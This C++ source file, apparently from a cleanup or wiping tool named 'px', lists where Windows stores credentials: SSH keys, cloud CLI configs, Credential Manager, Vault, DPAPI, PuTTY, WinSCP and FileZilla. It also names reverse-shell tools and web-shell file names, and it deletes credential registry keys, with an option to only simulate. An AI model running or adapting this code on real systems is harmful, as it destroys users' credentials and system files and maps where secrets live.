#include "px.hpp"

namespace {
const std::vector<std::wstring> kShellExt = {
    L".ps1", L".psm1", L".bat", L".cmd", L".vbs", L".vbe", L".js", L".jse",
    L".sh", L".bash", L".py", L".pyw", L".pl", L".rb", L".php", L".php3",
    L".php4", L".php5", L".phtml", L".asp", L".aspx", L".ashx", L".jsp",
    L".jspx", L".cgi", L".exe", L".dll", L".jar" };

const std::vector<std::wstring> kCredFiles = {
    L"id_rsa", L"id_rsa.pub", L"id_ed25519", L"id_ed25519.pub", L"id_dsa",
    L"id_ecdsa", L"known_hosts", L"known_hosts.old", L"authorized_keys",
    L"config", L".netrc", L"_netrc", L".git-credentials", L".gitconfig",
    L".pgpass", L".my.cnf", L"Default.rdp", L".telnetrc", L".puttyrc",
    L"credentials", L"credentials.xml", L"sitemanager.xml", L"recentservers.xml",
    L"filezilla.xml", L"WinSCP.ini", L"winscp.ini", L"servers.conf",
    L"client.ovpn", L"vpnconfig.ovpn", L"creds.txt", L"passwords.txt" };
}

namespace px::creds {

void all(const Config& c, Stats& st) {
    auto up = util::expand(L"%USERPROFILE%");
    auto ad = util::expand(L"%APPDATA%");
    auto la = util::expand(L"%LOCALAPPDATA%");
    auto pd = util::expand(L"%ProgramData%");

    // ---- credential stores ----
    for (auto d : { L"\\.ssh", L"\\.aws", L"\\.azure", L"\\.kube", L"\\.docker",
                    L"\\.gnupg", L"\\.config\\gh", L"\\.config\\gcloud",
                    L"\\.config\\heroku", L"\\.config\\rclone", L"\\.config\\hugo",
                    L"\\.terraform.d", L"\\.gradle", L"\\.m2", L"\\.nuget" })
        files::tree(up + d, c, st, L"cred");

    for (auto d : { ad + L"\\Subversion\\auth", ad + L"\\GitHub CLI",
                    ad + L"\\FileZilla", ad + L"\\PuTTY", ad + L"\\OpenVPN",
                    ad + L"\\Microsoft\\Credentials", la + L"\\Microsoft\\Credentials",
                    ad + L"\\Microsoft\\Vault", la + L"\\Microsoft\\Vault",
                    pd + L"\\Microsoft\\Vault", ad + L"\\Microsoft\\Protect",
                    la + L"\\Microsoft\\Protect", pd + L"\\ssh",
                    la + L"\\Microsoft\\Windows\\Terminal Server Client",
                    up + L"\\Documents\\Default.rdp" })
        files::tree(d, c, st, L"cred");

    files::names(up, kCredFiles, c, st, L"cred");
    files::names(up + L"\\Documents", { L"Default.rdp" }, c, st, L"cred");
    files::names(up + L"\\Desktop", kCredFiles, c, st, L"cred");
    files::names(up + L"\\Downloads", kCredFiles, c, st, L"cred");

    // credential-bearing registry
    for (auto k : { L"Software\\SimonTatham\\PuTTY",
                    L"Software\\Martin Prikryl\\WinSCP 2",
                    L"Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings\\Connections",
                    L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows Messaging Subsystem\\Profiles",
                    L"Software\\Microsoft\\Office\\Common\\Identity\\Identities",
                    L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Passwords" })
        if (!c.dry_run && RegDeleteTreeW(HKEY_CURRENT_USER, k) == ERROR_SUCCESS) ++st.keys;

    // ---- shells / reverse shells / webshells ----
    if (c.m_shells) {
        for (auto d : { util::known(FOLDERID_Desktop), util::known(FOLDERID_Downloads),
                        util::known(FOLDERID_Documents),
                        util::expand(L"%SystemRoot%\\System32\\WindowsPowerShell\\v1.0") })
            files::tree(d, c, st, L"shell", kShellExt, 3);

        files::names(util::known(FOLDERID_Desktop),
                     { L"profile.ps1", L"Microsoft.PowerShell_profile.ps1",
                       L"shell.ps1", L"rev.ps1", L"reverse.ps1", L"payload.ps1",
                       L"shell.php", L"cmd.php", L"upload.php", L"shell.aspx",
                       L"cmd.aspx", L"shell.jsp", L"nc.exe", L"ncat.exe",
                       L"socat.exe", L"plink.exe", L"chisel.exe" },
                     c, st, L"shell");
    }
}

} // namespace px::creds